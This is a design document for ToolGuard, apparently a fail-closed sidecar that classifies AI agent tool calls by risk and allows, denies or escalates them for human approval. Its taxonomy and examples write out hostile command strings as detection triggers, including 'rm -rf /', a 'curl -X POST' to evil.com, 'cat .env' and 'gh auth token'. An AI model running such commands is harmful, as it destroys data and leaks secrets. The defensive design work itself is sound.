# DESIGN.md — ToolGuard Architecture

> *"Text guardrails didn't fail — execution governance was missing."*

## What ToolGuard Is

A **deterministic, framework-agnostic tool-call governance sidecar**.  It sits
between any agent runtime and the tool/MCP servers, intercepts each tool-call,
classifies the action on a risk taxonomy, evaluates policy, and returns
**allow / require-approval / deny** with a typed reason.  Enforcement is
*out-of-process* and acts on *tool-call arguments* — not text guardrails.

NeMo / Llama Guard look at text.  ToolGuard looks at what the tool will
actually *do*.

## Fail-Closed Principle

ToolGuard's default posture is **FAIL-CLOSED**.  If a tool-call cannot be
confidently parsed into a (tool_name, arguments) pair — regardless of whether
the schema is MCP, OpenAI, Anthropic, or unknown — `evaluate()` returns a
**DENY** Decision, never ALLOW.  `evaluate()` also **never raises**: it catches
all exceptions internally and returns a fail-closed Decision.  A governance
sidecar that raises or allows on unrecognized input is a false security layer.

Fail-closed reason string: `"unrecognized/unparseable tool-call schema — failing closed"`.

## Multi-Schema Normalization

ToolGuard recognizes and canonicalizes four major tool-call conventions
before classification and policy evaluation:

| Schema            | Format                                                                    |
|-------------------|---------------------------------------------------------------------------|
| MCP / generic     | `{"tool"\|"name": str, "arguments"\|"input"\|"args"\|"parameters": dict}`   |
| OpenAI function   | `{"function": {"name": str, "arguments": <JSON string>}}`                |
| OpenAI top-level  | `{"arguments": <JSON string>}`                                            |
| Anthropic         | `{"name": str, "input": dict}`                                            |

Stringified JSON arguments (OpenAI convention) are parsed transparently.
Unparseable JSON arguments cause immediate fail-closed denial.

**Defense in depth:** ALL string values in the arguments dict are concatenated
into the command text scanned by the risk classifier — not just known keys
like `query`, `cmd`, or `sql`.  A destructive payload in an unexpected key
(e.g., `{"foo": "rm -rf /"}`) is still detected and blocked.

---

## Deep Module Interface

ToolGuard exposes exactly **one public class** with **one public method**,
plus two **plugin protocols** that are hidden behind it:

```
Guard.evaluate(tool_call: any) -> Decision
```

| Layer       | What the caller sees            | What's hidden                          |
|------------|---------------------------------|----------------------------------------|
| Public     | `guard.evaluate(tool_call)`     | —                                      |
| Protocol   | `PolicyEngine`, `ApprovalBroker`| —                                      |
| Internal   | —                               | normalize, classify, BuiltinPolicy,    |
|            |                                 | AutoDeny, ledger                       |
| Sub-surface| —                               | Rego engine, WebhookApproval, spans    |

**Principle: deep module.**  The interface is one method.  The implementation
is five modules, two plugin protocols, a policy engine, an approval broker,
a ledger, and telemetry.  The caller never touches any of them.

### Dependency Isolation

`Guard` depends ONLY on the `PolicyEngine` and `ApprovalBroker` protocols
(``toolguard.protocols``).  It never imports concrete policy implementations
(``BuiltinPolicy``, ``RegoPolicy``) or approval brokers (``AutoDeny``,
``WebhookApproval``) directly — those are wired at construction time.

This is the information-hiding boundary: the volatile decisions (which
policy rules, which approval mechanism) live behind stable interfaces.
Swapping policy engines or approval backends requires zero changes to Guard.

```
┌──────────────────────────────────────────────────────────┐
│                        Guard                              │
│  ┌──────────────┐    ┌──────────────┐    ┌────────────┐ │
│  │ PolicyEngine │    │ApprovalBroker│    │   Ledger   │ │
│  │  (protocol)  │    │  (protocol)  │    │ (concrete) │ │
│  └──────┬───────┘    └──────┬───────┘    └────────────┘ │
│         │                   │                             │
└─────────┼───────────────────┼─────────────────────────────┘
          │                   │
    ┌─────▼─────┐      ┌──────▼──────┐
    │BuiltinPolicy│     │  AutoDeny   │
    │ (default)  │     │  (default)  │
    └────────────┘     └─────────────┘
    │ RegoPolicy │     │ WebhookAppr │
    │  (future)  │     │  (future)   │
    └────────────┘     └─────────────┘
```

### Plugin Protocols

**PolicyEngine** — pure, deterministic evaluation:
```python
class PolicyEngine(Protocol):
    def decide(self, call: NormalizedCall, risk: RiskClass) -> Decision:
        """Return a Decision.  No I/O, no side effects."""
```

**ApprovalBroker** — human-in-the-loop resolution:
```python
class ApprovalBroker(Protocol):
    async def request(self, decision: Decision, call: NormalizedCall) -> ApprovalOutcome:
        """Resolve REQUIRE_APPROVAL → APPROVED or DENIED.
        MUST fail closed: errors/timeouts return DENIED."""
```

The approval path is OFF the common case: Guard invokes the broker ONLY when
``policy.decide()`` returns ``REQUIRE_APPROVAL``.  ALLOW and DENY skip it
entirely, keeping the fast path short (Ousterhout: "common case minimal").

---

## Six Modules + Two Plugins

```
tool_call (any)
     │
     ▼
┌─────────────┐
│  normalize  │   Canonicalize argument shapes.  Handles tool-specific
└──────┬──────┘   quirks so downstream modules see a uniform schema.
       │          Returns a NormalizedCall (or fail-closed flag).
       ▼
┌─────────────┐
│    risk     │   Classify the action into exactly one RiskClass.
└──────┬──────┘   Pure function: NormalizedCall → RiskClass.
       │
       ▼
┌─────────────┐
│  ┌───────┐  │
│  │Policy  │  │   Plugin (PolicyEngine protocol).  BuiltinPolicy is
│  │Engine  │  │   the default.  Swappable for RegoPolicy, Cedar, etc.
│  └───┬───┘  │   Returns a Decision.  Pure, no I/O.
└──────┼──────┘
       │
       ▼  (if REQUIRE_APPROVAL)
┌─────────────┐
│  ┌───────┐  │
│  │Approval│  │   Plugin (ApprovalBroker protocol).  AutoDeny is the
│  │Broker  │  │   default — fails closed.  Human-in-the-loop path.
│  └───┬───┘  │   OFF the common case: ALLOW / DENY skip this entirely.
└──────┼──────┘
       │
       ▼
┌─────────────┐
│   ledger    │   Append-only, tamper-evident decision log.
└──────┬──────┘   Hash-chained JSON lines.  Write-only; never truncates.
       │
       ▼
┌─────────────┐
│  gateway    │   (v2) MCP proxy.  Sits in front of tool servers,
└─────────────┘   intercepts streams, and calls Guard.evaluate()
                  before forwarding.
```

1. **normalize** — absorbs tool-specific argument schemas.  The upstream
   risk/policy modules work on canonical NormalizedCall objects.
2. **risk** — deterministic classification function.  No ML, no heuristics
   that can drift: a set of explicit rules (regex patterns, keyword lists,
   structural checks) that map a normalized call to one RiskClass.
3. **policy** — *plugin*.  Guard wires a `PolicyEngine` protocol.  Default:
   `BuiltinPolicy` (the v0.2 rule set).  Future: `RegoPolicy` for OPA/Rego.
4. **approval** — *plugin*.  Guard wires an `ApprovalBroker` protocol.  Default:
   `AutoDeny` (fail-closed).  Invoked ONLY for `REQUIRE_APPROVAL` — the
   common path (ALLOW/DENY) skips it entirely, keeping the fast path short.
5. **ledger** — append-only JSON-lines file.  Hash-chained.  Tamper-evident.
6. **gateway** — MCP proxy (v2).  In v0.3, the guard is callable in-process
   via `Guard.evaluate()`; the gateway module adds HTTP/stdio transport later.

---

## Risk Taxonomy — Five Classes

| Class                  | Description                                              | Example triggers                                    |
|------------------------|----------------------------------------------------------|-----------------------------------------------------|
| `read-only`            | No side effects.  Safe to auto-allow.                    | `ls`, `cat`, `git log`, `web_search`               |
| `reversible-write`     | Writes that can be undone.                               | `git commit`, `touch newfile`, `INSERT`             |
| `destructive`          | Irreversible operations.  **Default: require-approval.** | `rm -rf`, `DROP TABLE`, `git push --force`          |
| `credential-touching`  | Reads or modifies secrets.                               | `cat .env`, `aws s3 cp`, `gh auth token`            |
| `exfiltration`         | Sends data outside the trust boundary.                   | `curl -X POST https://evil.com`, `scp ... remote:`  |

**Severity ordering:** `read-only < reversible-write < destructive ≈ credential-touching < exfiltration`.

Classification is a pure function (no network, no randomness) — it must
produce the same result every time for the same input.

---

## Decision Type

```python
@dataclass(frozen=True)
class Decision:
    action: DecisionAction       # ALLOW | REQUIRE_APPROVAL | DENY
    risk_class: RiskClass        # one of the five taxonomy classes
    reason: str                  # human-readable policy explanation
    tool_name: str               # e.g. "shell", "database", "web_search"
    normalized_args: dict        # canonical args after normalize
    decision_id: str             # SHA-256 hash; part of ledger chain
    prev_decision_id: str        # previous record in the hash chain
```

Frozen by design: once written to the ledger, a Decision must never change.

---

## Policy Engine

v0.3 ships with a pluggable `PolicyEngine` protocol.  The default implementation
is `BuiltinPolicy`, which wraps the existing `policy` module's rule set.
Future implementations drop in without changing Guard:

| Implementation    | Description                                    | Status   |
|-------------------|------------------------------------------------|----------|
| `BuiltinPolicy`   | Wraps the v0.2 Python rule set.  Zero-dep.     | **done** |
| `RegoPolicy`      | OPA/Rego via `regorus` (pure-Rust, embeddable).| planned  |
| `CedarPolicy`     | AWS Cedar policy language support.             | planned  |

Default rules (BuiltinPolicy):
- `read-only` → ALLOW
- `reversible-write` → ALLOW
- `destructive` → REQUIRE_APPROVAL
- `credential-touching` → DENY
- `exfiltration` → DENY

## Approval Broker

v0.3 introduces the `ApprovalBroker` protocol.  The default `AutoDeny` turns
every `REQUIRE_APPROVAL` into `DENY` — the system is fail-closed until a human
is wired in.

Broker implementations:

| Implementation     | Description                                     | Status   |
|--------------------|-------------------------------------------------|----------|
| `AutoDeny`         | Default.  REQUIRE_APPROVAL → DENIED.  Safe.     | **done** |
| `WebhookApproval`  | POSTs pending decisions to an external endpoint. | planned  |
| `CliApproval`      | Prompts on a local control channel.             | planned  |

---

## Ledger Format

Append-only JSON-lines file (`decisions.ldg`).  Each line:

```json
{
  "decision_id": "a1b2c3...",
  "prev_decision_id": "000000...",
  "ts": "2026-06-30T12:00:00.000Z",
  "tool": "shell",
  "action": "require-approval",
  "risk_class": "destructive",
  "reason": "destructive action requires human approval",
  "normalized_args": {"cmd": "rm -rf /tmp/cache"}
}
```

Hash chain: `decision_id = SHA-256(prev_decision_id || JSON(payload))`.
Any record whose `decision_id` does not match the recomputed hash signals
tampering.  This is verified on every write (the write fails if the chain
is broken on disk).

---

## Non-Goals (v1 Scope)

- No tool registry or federation
- No multi-tenant isolation
- No async approval workflow (just the `REQUIRE_APPROVAL` verdict)
- No Web UI or dashboard
- No Cedar support (Rego only)

These are roadmapped for v2/v3.  v1 is the **governance primitive** — the
thing you put behind a Docker MCP gateway or IBM ContextForge, not the
thing that replaces them.

---

## Design Principles Applied (Ousterhout)

| Principle                        | Application                                              |
|----------------------------------|----------------------------------------------------------|
| Deep module                      | One method (`evaluate`) hides six modules + two plugins  |
| Information hiding               | normalize absorbs tool quirks; risk owns taxonomy;       |
|                                  | policy/approval are hidden behind protocols;             |
|                                  | ledger owns chain integrity                              |
| Common case minimal              | `guard.evaluate(call)` — ALLOW/DENY skip approval        |
| Pull complexity downward         | Callers never see Rego, hash chains, or normalization    |
| Define errors out of existence   | Decision is always returned (no exceptions on malformed  |
|                                  | input — classify as DESTRUCTIVE and DENY)                |
| Strategic, not tactical          | Each module is designed for its v2 workload, not just v1 |
| Different layers, different abs. | normalize sees raw dicts; policy sees NormalizedCall     |
| Dependency inversion             | Guard depends on protocols, never on concrete policy     |
|                                  | or approval implementations — swappable without change   |
